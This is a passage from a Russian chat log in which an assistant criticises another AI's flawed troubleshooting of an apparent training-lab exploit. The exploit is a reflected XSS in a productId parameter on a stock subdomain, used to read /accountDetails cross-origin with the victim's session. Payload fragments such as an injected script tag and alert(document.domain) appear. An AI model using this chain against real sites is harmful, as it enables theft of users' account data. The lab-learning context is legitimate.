Важное замечание: в Burp Repeater JavaScript не выполняется. Проверка alert имеет смысл только в реальном браузере. Если вы открываете URL в браузере и видите страницу ошибки сертификата — это и есть проявление HTTPS-First, а не отсутствие XSS.
Таким образом, ваш XSS-вектор найден верно (productId на stock.), но для его активации в современных браузерах требуется обход HTTPS-First. Без этого шага любой эксплойт, включая alert, не сработает.

## [2026-12-06T20:22:31Z] ASSISTANT

Если коротко: нет, верить этому разбору целиком нельзя. Там нейросеть на каждом шаге противоречит сама себе, гадает вслепую и в конце вообще выдумала нерабочую схему с `history.back()`.

Вот что конкретно там криво и почему описанное так не работает:

1. **Самопротиворечие в 1-м ответе про `%3Cscript%3E`.**
   Модель пишет: "браузер не декодирует `%3Cscript%3E`, поэтому на сервер уходит буквальная строка `%3Cscript%3E`", и через строчку советует оставить открывающий `<script>` сырым, потому что "браузер сам закодирует его при переходе". Она путает стороны: браузер при переходе как раз и превращает сырой `<script>` в `%3Cscript%3E`, а декодирует URL-кодирование уже сам сервер при разборе query-параметра. Оба варианта доходят до сервера в одинаковом виде.

2. **Метания между `productId` и `storeId`.**
   Во 2-м ответе в твоем же `400 Bad Request` уже лежала строка `Invalid product ID: 4<script>...</script>` с `Content-Type: text/html; charset=utf-8` и явной синтаксической ошибкой в JS (пробелы вместо `+` перед `encodeURIComponent`, потому что сырой `+` в URL-параметре сервер превратил в пробел). Модель этого не увидела, заявила, что XSS в `productId` вообще невозможен из-за проверки на число, и погнала тебя в `storeId`. Когда `storeId` отдал сухой `Stock level: 152` без отражения, она просто переобулась и сказала ровно обратное: статус `400` не мешает выполнению скрипта в HTML.

3. **Пропущенный `HTTP/2` в ответах из Burp.**
   Ты кидал запрос с `HTTP/1.1`, но все ответы из Burp вернулись с `HTTP/2` (`HTTP/2 400 Bad Request`, `HTTP/2 200 OK`). В Burp `HTTP/2` идет поверх TLS (HTTPS). Значит, в Repeater соединение шло по HTTPS (или сам таргет у тебя настроен на HTTPS), и никакой ошибки сертификата там не возникло. При этом сама модель дальше рассуждает так, будто ты стучался по голому HTTP.

4. **Выдуманная проблема в 4-м ответе и сломанная логика с `history.back()`.**
   - В последнем сообщении ты просто показал два ответа из Burp Repeater (где уже нормальный отраженный HTML с `alert(document.domain)` и с `+encodeURIComponent`), и ни слова не писал, что открывал это в браузере и словил ошибку сертификата. Модель выдумала этот симптом с потолка, просто пересказав найденную в поиске статью про HTTPS-First в Chrome.
   - Ее рецепт "сначала жертва открывает твой `/exploit/`, а потом скрипт делает `history.back()` и попадает на предыдущую страницу с 302-редиректом" не работает. Бот жертвы заходит на `/exploit/` напрямую. В истории вкладки перед `/exploit/` никакого твоего 302-редиректа нет, поэтому `history.back()` либо никуда не уйдет из-за пустой истории, либо вернет жертву на случайную предыдущую страницу.

5. **Что на самом деле нужно проверить:**
   В последнем `HTTP/2 400` отраженный JS уже синтаксически целый (`+encodeURIComponent` на месте). Дальше гадать по Repeater смысла нет, потому что Repeater не выполняет JS и не показывает поведение браузера. Чтобы увидеть, где именно рвется цепочка, нужно смотреть реальное поведение в браузере (DevTools -> Network и Console):
   - Открывается ли вообще `http://stock...` с `alert(document.domain)` в браузере (и есть ли там реальный редирект/апгрейд на `https://` с ошибкой сертификата, или скрипт спокойно запускается).
   - Если скрипт запускается, что происходит с XHR к `/accountDetails` (какие CORS-заголовки реально возвращает сервер на `Origin: http://stock...`, и не режет ли браузер куку `session` из-за `SameSite` или перехода с HTTP на HTTPS).
